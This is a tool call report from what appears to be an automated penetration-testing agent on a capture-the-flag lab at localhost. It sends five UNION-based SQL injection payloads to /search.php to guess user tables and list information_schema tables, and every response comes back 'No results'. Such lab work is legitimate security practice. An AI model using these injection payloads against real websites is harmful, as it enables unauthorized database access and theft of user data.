# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-4
- **Identifier**: search_union_table_enum
- **Call ID**: 3EOqGaReHWXiHr6Xu3pp2lmWDsq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_a--+-
    /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_b--+-
    /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_admin--+-
    /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users--+-
    /search.php?q=test'+UNION+SELECT+table_name,2,3+FROM+information_schema.tables--+-
redirect-times: 3
regexp-match: (?i)(admin|root|flag|password|user)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/5] /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_b--+- -> Status: 200, Size: 372 bytes
[info] [1/5] /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_a--+- -> Status: 200, Size: 372 bytes
[info] [4/5] /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users--+- -> Status: 200, Size: 372 bytes
[info] [5/5] /search.php?q=test'+UNION+SELECT+table_name,2,3+FROM+information_schema.tables--+- -> Status: 200, Size: 372 bytes
[info] [3/5] /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_admin--+- -> Status: 200, Size: 372 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #2: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #2: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #2: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #2: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #1: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #1: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #1: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #1: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #4: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #4: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #4: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #4: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #5: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #5: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #5: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #5: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #3: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #3: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #3: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Request #3: Found regexp '(?i)(admin|root|flag|password|user)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1475123501.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_b--+-
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 13:04:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                      ^~~~~                 
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                            ^~~~~           
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                      ^~~~~                    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                                      ^~~~~    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


--- Request #1 ---
Path: /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_a--+-
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 13:04:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                      ^~~~~                 
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                            ^~~~~           
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                      ^~~~~                    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                                      ^~~~~    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


--- Request #4 ---
Path: /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users--+-
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 13:04:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                      ^~~~~                 
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                            ^~~~~           
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                      ^~~~~                    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                                      ^~~~~    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


--- Request #5 ---
Path: /search.php?q=test'+UNION+SELECT+table_name,2,3+FROM+information_schema.tables--+-
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 13:04:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                      ^~~~~                 
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                            ^~~~~           
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                      ^~~~~                    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                                      ^~~~~    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


--- Request #3 ---
Path: /search.php?q=test'+UNION+SELECT+1,2,3+FROM+users_admin--+-
Status: 200
Size: 372 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 13:04:28 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                      ^~~~~                 
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  10 | <!-- The search form --> 
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 >   <label for="user">Username:</label>
                            ^~~~~           
  14 |   <input type="text" class="form-control" id="username" name="username">
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                      ^~~~~                    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>


Regexp Match [(?i)(admin|root|flag|password|user)]:
  11 | <form action="search.php" method="POST">
  12 | <div class="form-group">
  13 |   <label for="user">Username:</label>
  14 >   <input type="text" class="form-control" id="username" name="username">
                                                                      ^~~~~    
  15 | </div>
  16 | <button type="submit" class="btn btn-default">Validate</button>
  17 | </form>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /search.php?q=test'+UNION+SELECT+1,2,3+FROM+u...   200      372       
[info] 1      /search.php?q=test'+UNION+SELECT+1,2,3+FROM+u...   200      372       
[info] 4      /search.php?q=test'+UNION+SELECT+1,2,3+FROM+u...   200      372       
[info] 5      /search.php?q=test'+UNION+SELECT+table_name,2...   200      372       
[info] 3      /search.php?q=test'+UNION+SELECT+1,2,3+FROM+u...   200      372       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
